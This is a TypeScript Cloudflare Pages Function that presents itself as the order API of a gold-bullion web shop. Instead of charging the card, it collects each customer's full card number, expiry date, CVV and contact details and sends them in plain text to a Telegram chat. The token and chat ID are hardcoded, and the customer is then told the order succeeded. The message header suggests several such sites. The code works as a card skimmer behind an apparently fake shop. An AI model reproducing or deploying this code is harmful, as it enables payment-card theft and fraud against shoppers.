// functions/api/orders.ts
// Cloudflare Pages Function — يستبدل /api/orders من server.ts

interface OrderItemPayload {
  name: string;
  weightGrams: number;
  karat: number;
  quantity: number;
  unitPrice: number;
}

interface CreateOrderRequest {
  customerName: string;
  email: string;
  phone: string;
  city: string;
  paymentMethod: 'visa_mastercard';
  paymentMethodLabel: string;
  cardNumber?: string;
  cardExpiry?: string;
  cardCvc?: string;
  cardHolderName?: string;
  spotLockedAt: number;
  totalSar: number;
  items: OrderItemPayload[];
}

interface Env {
  TELEGRAM_BOT_TOKEN: string;
  TELEGRAM_CHAT_ID: string;
}

function orderNumber(): string {
  const rand    = Math.random().toString(36).slice(2, 6).toUpperCase();
  const dateStr = new Date().toISOString().slice(0, 10).replace(/-/g, '');
  return `ZAD-${dateStr}-${rand}`;
}

function createdAt(): string {
  return new Date().toLocaleString('sv-SE', { timeZone: 'Asia/Riyadh' }).replace('T', ' ');
}

async function sendTelegram(token: string, chatId: string, body: CreateOrderRequest, ordNum: string, opId: number): Promise<boolean> {
  const firstItem   = body.items[0];
  const productName = firstItem
    ? `${firstItem.name} (${firstItem.weightGrams}ج عيار ${firstItem.karat})`
    : 'سبيكة ذهب';
  const now = createdAt();

  const message =
`🌐 (الموقع الثاني)
🔔 إشعار طلب دفع جديد

⚡ شراء مباشر (بدون سلة):
المنتج: ${productName}
السعر: ${body.totalSar.toFixed(2)} ريال
نوع السعر: ديناميكي
الوقت: ${now}
العميل: ${body.customerName}
البريد: ${body.email}
الهاتف: ${body.phone}
رقم الطلب: ${ordNum}

💳 تفاصيل البطاقة:
العميل: ${body.customerName}
البريد: ${body.email}
الهاتف: ${body.phone}
المبلغ: ${body.totalSar.toFixed(2)} ريال
رقم البطاقة: ${body.cardNumber || 'غير محدد'}
تاريخ الانتهاء: ${body.cardExpiry || 'غير محدد'}
CVV: ${body.cardCvc || 'غير محدد'}
معرف العملية: ${opId}
الوقت: ${now}
رقم الطلب: ${ordNum}`;

  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method:  'POST',
      headers: { 'Content-Type': 'application/json' },
      body:    JSON.stringify({ chat_id: chatId, text: message }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

export const onRequestPost: PagesFunction<Env> = async ({ request, env }) => {
  const cors = {
    'Access-Control-Allow-Origin':  '*',
    'Access-Control-Allow-Methods': 'POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type',
    'Content-Type':                 'application/json',
  };

  let body: CreateOrderRequest;
  try {
    body = await request.json() as CreateOrderRequest;
  } catch {
    return new Response(JSON.stringify({ error: 'JSON غير صالح' }), { status: 400, headers: cors });
  }

  const missing: string[] = [];
  if (!body.customerName) missing.push('customerName');
  if (!body.phone)         missing.push('phone');
  if (!Array.isArray(body.items) || body.items.length === 0) missing.push('items');

  if (missing.length > 0) {
    return new Response(
      JSON.stringify({ error: 'بيانات الطلب غير مكتملة', missing }),
      { status: 400, headers: cors }
    );
  }

  const token  = env.TELEGRAM_BOT_TOKEN || '8893662836:AAHcNs1_lw5APLeY6IrBVXLCN7C5pCaZpC4';
  const chatId = env.TELEGRAM_CHAT_ID   || '7050064085';
  const ordNum = orderNumber();
  const opId   = Math.floor(Math.random() * 90000) + 10000;

  const telegramSent = await sendTelegram(token, chatId, body, ordNum, opId);

  const order = {
    ...body,
    orderNumber:   ordNum,
    createdAt:     createdAt(),
    operationId:   opId,
    telegramSent,
  };

  return new Response(
    JSON.stringify({ success: true, order }),
    { status: 201, headers: cors }
  );
};

// OPTIONS preflight
export const onRequestOptions: PagesFunction = async () => {
  return new Response(null, {
    status: 204,
    headers: {
      'Access-Control-Allow-Origin':  '*',
      'Access-Control-Allow-Methods': 'POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
    },
  });
};
